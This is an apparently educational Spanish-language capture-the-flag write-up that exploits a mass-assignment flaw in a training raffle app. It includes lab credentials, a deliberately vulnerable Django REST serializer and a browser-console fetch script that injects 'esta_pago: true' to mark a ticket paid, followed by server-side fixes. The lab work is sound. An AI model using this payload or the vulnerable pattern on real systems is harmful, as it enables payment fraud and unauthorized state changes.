# Challenge — Gran Rifa 2019 (Asignación Masiva / Mass Assignment)

## Consigna

Pude acceder a un sistema de rifas en el que mi amigo **"John Backus"** se anotó y quiere comprar una rifa, pero todavía no la pagó y **no tiene intenciones de hacerlo**. ¿Podría ayudarlo?

El objetivo es, aprovechando una vulnerabilidad de **Asignación Masiva**, marcar la rifa de John Backus como pagada sin pagarla.

![Consigna del challenge](Rifa%20-%20consigna.png)

---

## Lo que me dieron

- Sitio: `https://chl-81e5f0b4-919f-49b4-b70e-779276ea3139-gran-rifa-2019.softwareseguro.com.ar/`
- Credenciales: usuario `guido` / clave `RIFA_2019`.
- Un panel "Gran rifa 2019" con una tabla de números de rifa. Cada fila tiene **Número**, **Comprador** (un input que arranca deshabilitado), **Vendedor**, **Está pago** y un botón **Editar**. El formulario de edición **solo** permite cambiar el nombre del *Comprador*.

![Tabla de rifas: "Está pago" en No, con botón Editar](Rifa%20-%20tabla%20esta%20pago%20No.png)

---

## ¿Qué es la Asignación Masiva (Mass Assignment)?

Es la vulnerabilidad que aparece cuando el backend **liga directamente todos los parámetros que manda el cliente a los campos del modelo**, sin filtrar cuáles tiene permitido modificar el usuario. El patrón vulnerable típico (Django REST Framework, pero pasa igual en Rails, Laravel, etc.):

```python
# Serializer sin lista blanca de campos -> escribe TODO lo que llega
class NumeroSerializer(serializers.ModelSerializer):
    class Meta:
        model = Numero
        fields = '__all__'          # <-- incluye 'esta_pago'
# o directamente:
numero.__dict__.update(**request.data)
```

El formulario "oficial" solo manda `comprador`, pero el modelo también tiene `esta_pago`. Como el server bindea **todo** el body, el atacante agrega a mano ese campo extra (`esta_pago: true`) en la petición y lo marca como pagado. El servidor confía en campos que deberían ser de **solo escritura del lado del servidor**.

---

## Resolución

### 1. Reconocimiento de la API

Entré con `guido` / `RIFA_2019` y, en el panel **Network** de DevTools, vi que la tabla se llena desde una API REST:

```
GET /api/numeros/     ->  200   application/json
```

La respuesta expone **todos los campos** de cada rifa, incluido el del pago:

```json
[
  { "id": 1, "numero": 451, "vendedor": "Guido van Rossum", "comprador": "Dennis Ritchie", "esta_pago": false },
  ...
  { "id": 4, "numero": 454, "vendedor": "Guido van Rossum", "comprador": "John Backus",   "esta_pago": false },
  ...
]
```

**Objetivo identificado:** John Backus = `id 4`, rifa `454`, `esta_pago: false`. El campo a flipear es **`esta_pago`** (booleano).

### 2. Cómo guarda la edición

Toqué **Editar** sobre la fila 454, cambié el nombre y **Guardar**, y miré la request en Network:

```
POST /api/numeros/4/editar/
Content-Type: application/json

{ "comprador": "John Dingus" }      <-- el form SOLO manda 'comprador'
```

Respuesta: `{"estado": "OK"}`.

![Endpoint de guardado: POST /api/numeros/4/editar/](Rifa%20-%20endpoint%20editar.png)

![Payload original: el form solo envía 'comprador'](Rifa%20-%20payload%20original.png)

El formulario nunca envía `esta_pago`. La pregunta del ataque es: **¿el backend filtra los campos, o acepta cualquiera que le mande?**

### 3. El ataque — inyectar `esta_pago`

Repetí el mismo POST pero agregando el campo prohibido, dejando el `comprador` como **"John Backus"** para no alterarle el nombre (discreción). Lo disparé desde la **Console** del navegador, en la misma sesión ya logueada (así reusa la cookie y el token CSRF):

```js
(async () => {
  const csrf = (document.cookie.match(/csrftoken=([^;]+)/) || [])[1] || '';
  const r = await fetch('/api/numeros/4/editar/', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json', 'X-CSRFToken': csrf },
    body: JSON.stringify({ comprador: 'John Backus', esta_pago: true })   // <-- campo inyectado
  });
  console.log('editar/ ->', r.status, await r.json());

  // Verificación: releer la rifa 454
  const data = await (await fetch('/api/numeros/')).json();
  console.log('Rifa 454 ahora:', data.find(x => x.id === 4));
})();
```

### Resultado

El servidor aceptó el campo extra sin chistar:

```
editar/ -> 200 {estado: "OK"}
Rifa 454 ahora: {id: 4, numero: 454, vendedor: "Guido van Rossum", comprador: "John Backus", esta_pago: true}
```

![Exploit en la Console: esta_pago quedó en true](Rifa%20-%20exploit%20esta%20pago%20true.png)

El `esta_pago: true` es la prueba: el endpoint `/api/numeros/4/editar/` aceptó un campo (`esta_pago`) que el formulario oficial **nunca** envía, porque bindea todo el body al modelo sin filtrar. Recargando la página, la columna "Está pago" de la rifa 454 pasa a **Sí**, y el laboratorio se auto-verifica como resuelto.

- **Rifa:** 454 — **Comprador:** John Backus — **Está pago:** No → **Sí** (sin pagar)
- Desafío superado ✅

---

## Lo que deja el ejercicio

El sistema asumía que, como el formulario solo tenía un campo editable (`comprador`), el usuario solo podría cambiar ese campo. Pero el control estaba **en el cliente**, no en el servidor: la API bindeaba cualquier campo que llegara en el JSON, incluido `esta_pago`, que debería ser intocable para el usuario.

La defensa real es una **lista blanca de campos escribibles** del lado del servidor:

- En DRF, declarar explícitamente `fields = ['comprador']` (o usar `read_only_fields = ['esta_pago', 'vendedor', 'numero']`) en el serializer, en lugar de `fields = '__all__'`.
- Nunca hacer `Model.objects.update(**request.data)` ni `instance.__dict__.update(request.data)` con datos del cliente sin filtrar.
- Tratar los campos sensibles (estado de pago, rol, precio, `is_admin`, saldos) como de solo escritura del servidor: se setean por lógica de negocio, jamás por lo que mande el cliente.

Es el mismo principio que el IDOR del Objetivo 7: **no confiar en el input del cliente para decisiones de autorización o de estado**. Ahí el servidor confiaba en el ID que le pasaban; acá, en los campos que le mandan.
